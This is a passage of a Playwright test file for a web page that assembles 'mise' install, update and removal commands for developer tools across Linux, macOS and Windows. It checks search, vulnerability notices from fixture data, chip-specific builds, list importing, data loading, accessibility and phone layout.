    await system(page, name);
    expect(await installLines(page)).toEqual(['mise use -g conda:git']);
  }
  await page.evaluate(() => { window.location.hash = '#tools=conda:tmux'; });
  await expect(page.getByText('You opened a setup with 1 tool.')).toBeVisible();
});

test('search finds packages, tells same names apart and guesses what was meant', async ({ page }) => {
  await open(page);
  await page.keyboard.press('/');
  const box = page.getByRole('searchbox', { name: 'Find a tool' });
  await expect(box).toBeFocused();
  const results = page.getByRole('region', { name: 'Search results' });

  await box.fill('npm');
  await expect(results.getByRole('listitem').first()).toContainText('Node.js');
  await box.fill('air');
  await expect(results.getByRole('listitem')).toHaveText([/An R formatter/, /Live reload for Go/]);
  await expect(results.getByText('From conda-forge')).toHaveCount(1);
  await expect(results.getByText('From mise')).toHaveCount(1);
  await box.fill('numpy');
  await expect(results).toContainText('Python package');
  await expect(results).toContainText('No known vulnerabilities');
  await box.fill('only-linux');
  await expect(results).toContainText('Linux only');
  await box.fill('no-old-macs');
  await expect(results).toContainText('Runs on newer Macs');
  await expect(results).not.toContainText('only');
  await box.fill('yubikey');
  await expect(results.getByRole('button', { name: 'FiloSottile/yubikey-agent' })).toContainText('Linux and macOS only');
  await box.fill('filler-07');
  await expect(results).toContainText('Not checked for vulnerabilities');

  await box.fill('ripgerp');
  await results.getByRole('button', { name: 'ripgrep' }).click();
  await expect(box).toHaveValue('ripgrep');
  const cross = page.getByRole('button', { name: 'Clear the search' });
  await cross.click();
  await expect(box).toBeFocused();
  await expect(box).toHaveValue('');
  await expect(results).toHaveCount(0);
  await expect(cross).toHaveCount(0);
  await box.fill('nothing');
  await box.press('Escape');
  await expect(box).toHaveValue('');
  await box.fill('filler');
  await expect(results).toContainText('70 results');
  await expect(results.getByRole('listitem')).toHaveCount(30);
  await results.getByRole('button', { name: 'Show 30 more' }).click();
  await results.getByRole('button', { name: 'Show 10 more' }).click();
  await expect(results.getByRole('listitem')).toHaveCount(70);
  // Another search starts with its first thirty again.
  await box.fill('fille');
  await expect(results).toContainText('70 results for “fille”');
  await expect(results.getByRole('listitem')).toHaveCount(30);
});

test('a tool that has no version in common is named instead of promised', async ({ page }) => {
  await open(page, './#tools=conda:uneven');
  const same = setup(page).getByLabel('Same versions for everybody.');
  await expect(setup(page)).toContainText('Not for uneven: no single version is available for every computer.');
  await expect(same).toBeDisabled();
  await page.getByRole('button', { name: 'Web class' }).click();
  await same.check();
  expect(await installLines(page)).toEqual(['mise use -g conda:uneven', 'mise use -g conda:git@2.56.1', 'mise use -g node@26.15.1', 'mise use -g conda:pnpm@12.30.1', 'mise use -g conda:gh@2.108.0']);
});

test('known problems are shown before anything is copied, and the version that repairs them can come today', async ({ page }) => {
  await open(page, './#tools=python,conda:git');
  await setup(page).getByText('2 known vulnerabilities in 3.15.3').click();
  await expect(setup(page).getByRole('link', { name: 'CVE-2026-2222' })).toHaveAttribute('href', 'https://osv.dev/vulnerability/CVE-2026-2222');
  await expect(setup(page)).toContainText('3.15.4 repairs this. You get it from');

  await setup(page).getByRole('button', { name: 'Get it today: Python 3.15.4' }).click();
  expect(await installLines(page)).toEqual(['mise use -g --minimum-release-age 0d python', 'mise use -g conda:git']);
  expect(await checkLines(page)).toEqual(['mise install --minimum-release-age 0d --dry-run python', 'mise install --dry-run conda:git']);
  await expect(setup(page)).toContainText('You get 3.15.4 without the usual 3 days of waiting');
  await expect(setup(page)).not.toContainText('known vulnerabilities in 3.15.3');
  expect(page.url()).toContain('#tools=python,conda:git');
  await setup(page).getByRole('button', { name: / for Python 3\.15\.4$/ }).click();
  expect(await installLines(page)).toEqual(['mise use -g python', 'mise use -g conda:git']);
});

test('what a tool brings along is checked too, for the computer that was chosen', async ({ page }) => {
  await open(page, './#tools=conda:git,conda:gh');
  await system(page, 'Linux');
  await expect(setup(page)).toContainText('25 other packages come along. Up to 75 MB to download. For 12 of these 27 there is no vulnerability data.');
  await setup(page).getByText('Known vulnerabilities in 2 of the 25 packages it brings along').click();
  await expect(setup(page).getByRole('listitem').filter({ hasText: /^perl/ })).toHaveText(/perl 5\.44\.0 *CVE-2026-4444 *CVE-2026-5555/);
  await expect(setup(page).getByRole('link', { name: 'CVE-2026-6666' })).toHaveAttribute('href', 'https://osv.dev/vulnerability/CVE-2026-6666');
  await system(page, 'Windows');
  await expect(setup(page)).not.toContainText('Known vulnerabilities');
  await expect(setup(page)).toContainText('1 other package comes along. Up to 103 MB to download.');

  await page.getByRole('searchbox').fill('air');
  const [conda, mise] = [/An R formatter/, /Live reload for Go/].map((text) => page.getByRole('region', { name: 'Search results' }).getByRole('listitem').filter({ hasText: text }));
  await expect(conda).toContainText('Some in the package it brings along');
  await expect(conda).toContainText('4.5 MB');
  await expect(mise).not.toContainText('MB');
});

test('a computer with another chip gets what is made for it', async ({ page }) => {
  await open(page, './#tools=conda:no-old-macs,conda:uneven,conda:gap');
  // The page draws the arrow of this box itself. Without it nothing says that there is something to choose.
  await expect(setup(page).getByLabel('My chip is')).not.toHaveCSS('background-image', 'none');
  await system(page, 'macOS');
  expect(await installLines(page)).toEqual(['mise use -g conda:no-old-macs', 'mise use -g conda:uneven', 'mise use -g conda:gap']);
  await expect(setup(page).getByRole('listitem').filter({ hasText: 'mise use -g conda:uneven' })).toContainText('1.2');
  await chip(page, 'Intel');
  expect(await installLines(page)).toEqual(['mise use -g conda:uneven', 'mise use -g conda:gap']);
  await expect(setup(page)).toContainText('no-old-macs is not made for Intel Macs.');
  await expect(setup(page).getByRole('listitem').filter({ hasText: 'mise use -g conda:uneven' })).toContainText('1.1');
  await system(page, 'Windows');
  expect(await installLines(page)).toEqual(['mise use -g conda:no-old-macs', 'mise use -g conda:uneven', 'mise use -g aqua:Owner/gap']);
  await expect(setup(page)).toContainText('mise picks the version while installing, so it was not checked for vulnerabilities.');
  await system(page, 'macOS');
  await expect(setup(page).getByLabel('My chip is')).toHaveValue('x64');
});

test('a list from another computer turns into a setup', async ({ page }) => {
  await open(page);
  await page.getByRole('button', { name: 'Import my tools' }).click();
  const dialog = page.getByRole('dialog', { name: 'Start from what you already have' });
  // Each system has commands of its own, so the window gets taller or shorter. The tabs must not move from under the mouse.
  const tabs = async () => (await dialog.getByRole('group', { name: 'That computer has' }).boundingBox()).y;
  const before = await tabs();
  for (const [name, command] of [['Linux', 'apt-mark'], ['macOS', 'brew bundle'], ['Windows', 'winget export']]) {
    await dialog.getByRole('radio', { name }).check({ force: true });
    await expect(dialog).toContainText(command);
    expect(await tabs()).toBe(before);
  }
  const packages = [['Git.Git', '2.55.0'], ['OpenJS.NodeJS.LTS', '24.23.0'], ['Python.Python.3.14', '3.14.2'], ['Spotify.Spotify', '1.2'], ['air', '1.0'], ['Valve.Steam', '2.9']];
  await dialog.getByRole('textbox').fill(JSON.stringify({ Sources: [{ Packages: packages.map(([PackageIdentifier, Version]) => ({ PackageIdentifier, Version })) }] }));
  await expect(dialog).toContainText('4 tools found');
  await expect(dialog).toContainText('1 other match. Pick what you need');
  await expect(dialog).toContainText('1 name is not in the list');
  await dialog.getByLabel('air').check({ force: true });
  await dialog.getByLabel('Python 3.14').uncheck({ force: true });
  await dialog.getByRole('button', { name: 'Add 4 tools' }).click();
  await expect(dialog).toHaveCount(0);
  expect(await installLines(page)).toEqual(['mise use -g conda:git', 'mise use -g node@24', 'mise bootstrap packages use -g --yes winget:Valve.Steam', 'mise use -g conda:air']);
});

test('an app gets the line for each system, and the page says what is different about it', async ({ page }) => {
  await open(page);
  await tool(page, 'VS Code').click();
  const app = (name) => `mise bootstrap packages use -g --yes ${name}`;
  expect(await installLines(page)).toEqual([app('winget:Microsoft.VisualStudioCode')]);
  await expect(setup(page)).toContainText('VS Code comes from winget: always the newest version, with no 3 days of waiting and no vulnerability check. Windows may ask for permission, and the licence is accepted for you.');
  await expect(setup(page)).not.toContainText('to download');
  await expect(setup(page).getByLabel('Keep the tools up to date.')).toHaveCount(0);
  await expect(setup(page).getByRole('button', { name: 'download mise.toml' })).toHaveCount(0);

  await page.getByRole('searchbox').fill('steam');
  const result = page.getByRole('region', { name: 'Search results' }).getByRole('listitem').first();
  await expect(result).toContainText('macOS and Windows only');
  await result.getByRole('button', { name: 'Steam' }).click();
  await page.getByRole('searchbox').fill('');
  await tool(page, 'Git 2.56.1').click();
  await expect(setup(page)).toContainText('VS Code and Steam come from winget');
  await expect(setup(page)).toContainText('More than 90 MB to download.');
  await system(page, 'macOS');
  expect(await installLines(page)).toEqual([app('brew-cask:visual-studio-code'), app('brew-cask:steam'), 'mise use -g conda:git']);
  await expect(setup(page)).toContainText('VS Code and Steam come from Homebrew’s list of Mac apps');
  await system(page, 'Linux');
  expect(await installLines(page)).toEqual(['flatpak remote-add --user --if-not-exists flathub https://flathub.org/repo/flathub.flatpakrepo', app('flatpak-user:com.visualstudio.code'), 'mise use -g conda:git']);
  await expect(setup(page)).toContainText('Steam is not on Flathub.');
  await expect(setup(page).getByRole('link', { name: 'Flatpak' })).toBeVisible();

  await system(page, 'Windows');
  await setup(page).getByText('Update or remove the tools later').click();
  expect(await linesOf(page, 'Update everything')).toEqual(['mise self-update', 'mise upgrade', 'mise bootstrap packages upgrade --yes']);
  expect(await linesOf(page, 'Remove these tools')).toEqual([
    'mise unuse -g --yes conda:git', `mise config unset -g "bootstrap.packages.'winget:Microsoft.VisualStudioCode'"`, `mise config unset -g "bootstrap.packages.'winget:Valve.Steam'"`,
    'winget uninstall --exact --id Microsoft.VisualStudioCode', 'winget uninstall --exact --id Valve.Steam',
  ]);
  await setup(page).getByLabel('Same versions for everybody.').check();
  expect(page.url()).toContain('#tools=winget:Microsoft.VisualStudioCode,winget:Valve.Steam,conda:git@2.56.1');

  // Switching it off works from every place, also where the link has the name for another system.
  await open(page, './#tools=brew-cask:visual-studio-code,conda:wget,winget:Docker.DockerDesktop');
  await expect(tool(page, 'VS Code 1.151.1')).toHaveAttribute('aria-pressed', 'true');
  expect(await installLines(page)).toEqual([app('winget:Microsoft.VisualStudioCode'), app('winget:JernejSimoncic.Wget'), app('winget:Docker.DockerDesktop')]);
  await tool(page, 'VS Code 1.151.1').click();
  expect(page.url()).toContain('#tools=conda:wget,winget:Docker.DockerDesktop');
  await system(page, 'Linux');
  expect(await installLines(page)).toEqual(['mise use -g conda:wget']);
  await expect(setup(page).getByRole('link', { name: 'docs.docker.com' })).toHaveAttribute('href', 'https://docs.docker.com/get-started/get-docker/');
});

const TYPES = { html: 'text/html', js: 'text/javascript', css: 'text/css', json: 'application/json', svg: 'image/svg+xml', woff2: 'font/woff2' };

test('a first visit loads the small list, and nothing twice', async ({ page }) => {
  // The other tests answer in place of the server, which switches Safari's cache off. So here is a real server. It forbids
  // to keep anything: a file that index.html asks for early, but that the page then asks for in another way, comes twice.
  await page.unrouteAll();
  const files = lists();
  const asked = [];
  const server = createServer(async ({ url }, response) => {
    asked.push(url);
    const file = url === '/' ? 'index.html' : url.slice(1);
    const list = /^data\/(.+)\.json$/.exec(file)?.[1];
    const body = list ? JSON.stringify(files[list]) : await readFile(`dist/${file}`);
    response.writeHead(200, { 'content-type': TYPES[file.split('.').at(-1)], 'cache-control': 'no-store' }).end(body);
  });
  await once(server.listen(0, 'localhost'), 'listening');
  await page.addInitScript(() => {
    new MutationObserver(() => { window.wasIncomplete ||= document.body?.textContent.includes('Loading the tools'); }).observe(document, { childList: true, subtree: true });
  });
  try {
    await open(page, `http://localhost:${server.address().port}/`);
    await page.waitForLoadState('networkidle');
    expect.soft(asked.filter((url, at) => asked.indexOf(url) < at)).toEqual([]);
    // Names without versions are only for slow connections, because all of them move when the versions come.
    expect.soft(await page.evaluate(() => window.wasIncomplete)).toBe(false);
    expect([...new Set(asked)].filter((url) => url.startsWith('/data/'))).toEqual(['/data/popular.json']);
  } finally {
    server.close();
    server.closeAllConnections();
  }
});

test('the big lists only come when somebody needs them', async ({ page }) => {
  const asked = [];
  page.on('request', (request) => request.url().includes('/data/') && asked.push(/([^/]+)\.json$/.exec(request.url())[1]));
  /** Which lists a new window loads, with a setup in its address or without one. */
  const loads = async (address, act = () => {}) => {
    await page.goto('about:blank');
    asked.length = 0;
    await open(page, address);
    await act();
    await page.waitForLoadState('networkidle');
    // Without its cache, Safari's engine asks twice for the list that index.html asks for early.
    return [...new Set(asked)].toSorted();
  };
  const EVERYTHING = ['along-windows-x64', 'apps', 'packages', 'popular'];
  expect(await loads('./', async () => {
    await page.getByRole('button', { name: 'Web class' }).click();
    await system(page, 'Linux');
  })).toEqual(['popular']);
  expect(await loads('./', () => page.keyboard.press('/'))).toEqual(EVERYTHING);
  expect(await loads('./', () => page.getByRole('button', { name: 'Import my tools' }).click())).toEqual(EVERYTHING);
  // The name of a well-known app on another system is one of its names.
  expect(await loads('./#tools=brew-cask:visual-studio-code')).toEqual(['popular']);
  expect(await loads('./#tools=conda:git,conda:numpy', () => expect(setup(page).getByRole('button', { name: 'Remove numpy' })).toBeVisible())).toEqual(EVERYTHING);
  // Once this browser remembers a setup with such a tool, it needs its name.
  await page.getByRole('button', { name: 'I have looked' }).click();
  expect(await loads('./')).toEqual(EVERYTHING);
});

test('a list that is old or does not load is said out loud', async ({ page }) => {
  await serve(page, lists(50));
  await open(page);
  await expect(page.getByText('Versions checked 2 days ago. Newer ones may be out.')).toBeVisible();
  await tool(page, 'Node.js').click();

  // Some networks answer with a page of their own until somebody has signed in.
  await page.route('**/data/packages.json', (route) => route.fulfill({ contentType: 'text/html', body: '<h1>Welcome to our Wi-Fi</h1>' }));
  const results = page.getByRole('region', { name: 'Search results' });
  await page.getByRole('searchbox').fill('numpy');
  await expect(page.getByRole('alert')).toContainText('only well-known tools are shown');
  await expect(results).toHaveText('Nothing found for “numpy”.');
  await serve(page);
  await page.getByRole('button', { name: 'Try again' }).click();
  await expect(results).toContainText('1 result');
  await expect(page.getByRole('alert')).toHaveCount(0);

  // Only a new copy of the page can read a list that was made for a newer one. The setup is still there afterwards.
  await page.route('**/data/packages.json', (route) => route.fulfill({ json: { format: 99 } }));
  await page.reload();
  await page.getByRole('button', { name: 'Import my tools' }).click();
  const dialog = page.getByRole('dialog');
  await expect(dialog.getByRole('alert')).toContainText('only well-known tools are shown');
  await dialog.getByRole('textbox').fill('numpy');
  await expect(dialog).toContainText('None of these names are in the list.');
  await serve(page);
  await dialog.getByRole('button', { name: 'Try again' }).click();
  await expect(dialog).toHaveCount(0);
  await page.getByRole('searchbox').fill('numpy');
  await expect(results).toContainText('1 result');
  expect(await installLines(page)).toEqual(['mise use -g node@26']);
});

test('while the list is on its way the names are there already, and nothing untrue is said', async ({ page }) => {
  let arrive;
  const wait = new Promise((resolve) => { arrive = resolve; });
  await page.route('**/data/popular.json', async (route) => {
    await wait;
    await route.fulfill({ json: lists().popular });
  });
  // Safari's engine takes the list for a part of the page, so there nothing counts as loaded before it has come.
  await page.goto('./#tools=node@26', { waitUntil: 'commit' });
  await expect(page.getByText('Protocol Buffers')).toBeVisible();
  await expect(tool(page, 'Node.js')).toHaveCount(0);
  await expect(setup(page)).toContainText('node is being looked up…');
  await expect(setup(page)).not.toContainText('can be installed');
  arrive();
  await expect(tool(page, 'Node.js')).toHaveAttribute('aria-pressed', 'true');
  expect(await installLines(page)).toEqual(['mise use -g node@26']);
});

test('the copy button stays in reach of a long setup', async ({ page }) => {
  const many = Array.from({ length: 40 }, (_, i) => `conda:filler-${String(i).padStart(2, '0')}`);
  for (const [width, height] of [[1280, 720], [390, 700]]) {
    await page.setViewportSize({ width, height });
    await open(page, `./#tools=${many.join(',')}`);
    await setup(page).getByRole('button', { name: 'Remove filler-30' }).scrollIntoViewIfNeeded();
    await expect(step(page, 'Then, in a new window, install your tools').getByRole('button', { name: 'Copy' })).toBeInViewport({ ratio: 1 });
  }
});

test('it works with a keyboard and has no accessibility faults that a checker can find', async ({ page }) => {
  const check = async () => {
    // From the top, because a button that is just scrolling out of view behind a heading counts as too small.
    await page.evaluate(() => document.querySelectorAll('.pane').forEach((pane) => pane.scrollTo({ top: 0, behavior: 'instant' })));
    const { violations } = await new AxeBuilder({ page }).withTags(['wcag2a', 'wcag2aa', 'wcag21a', 'wcag21aa', 'wcag22aa']).analyze();
    expect(violations.map(({ id, nodes }) => `${id}: ${nodes.map(({ html, failureSummary }) => `${html} ${failureSummary}`).join('\n')}`)).toEqual([]);
  };
  await page.emulateMedia({ reducedMotion: 'reduce', colorScheme: 'light' });
  await open(page, './#tools=node@24,python,conda:tmux,conda:made-up,winget:Docker.DockerDesktop,winget:Google.Chrome,conda:numpy&name=Mixed');
  await expect(setup(page)).toContainText('conda:made-up is not in the package list');
  for (const summary of await setup(page).locator('summary').all()) await summary.press('Enter');
  for (const [name, colorScheme] of [['Windows', 'light'], ['macOS', 'dark'], ['Linux', 'light']]) {
    await page.emulateMedia({ colorScheme });
    await system(page, name);
    await check();
    // The ring around a name lies on the page, so it stands out from that, also when the name itself is yellow.
    await expect(tool(page, 'Python 3')).toHaveCSS('outline-color', colorScheme === 'dark' ? 'rgb(255, 255, 255)' : 'rgb(0, 0, 0)');
  }
  await page.getByRole('searchbox').fill('a');
  await expect(page.getByRole('region', { name: 'Search results' })).toBeVisible();
  await check();
  await page.getByRole('searchbox').fill('');

  const opener = page.getByRole('button', { name: 'Import my tools' });
  await opener.focus();
  await page.keyboard.press('Enter');
  await expect(page.getByRole('dialog')).toBeVisible();
  await page.getByRole('dialog').getByRole('textbox').fill('git\nair\nunknown-thing');
  await expect(page.getByRole('dialog')).toContainText('1 tool found');
  await check();
  await page.keyboard.press('Escape');
  await expect(page.getByRole('dialog')).toHaveCount(0);
  await expect(opener).toBeFocused();
});

test('it fits on a phone', async ({ page }) => {
  const fits = () => page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth);
  // The narrower one is a phone whose owner has enlarged the page.
  for (const width of [240, 320]) {
    await page.setViewportSize({ width, height: 640 });
    await open(page, './#tools=node@26,conda:git,python,conda:tmux&name=A+very+long+name+for+a+class+that+goes+on+and+on');
    expect(await fits(), `at ${width} pixels`).toBe(true);
    await page.getByRole('searchbox').fill('a-very-long-name-that-nobody-would-ever-give-to-a-tool');
    await expect(page.getByText('Nothing found for')).toBeVisible();
    expect(await fits(), `with a long word to search for, at ${width} pixels`).toBe(true);
    await page.getByRole('searchbox').fill('');
  }
  await page.getByRole('link', { name: 'See the lines' }).click();
  await expect(setup(page).getByRole('heading', { name: 'First, get mise' })).toBeInViewport();
  await expect(page.getByRole('link', { name: 'See the lines' })).not.toBeInViewport();
});
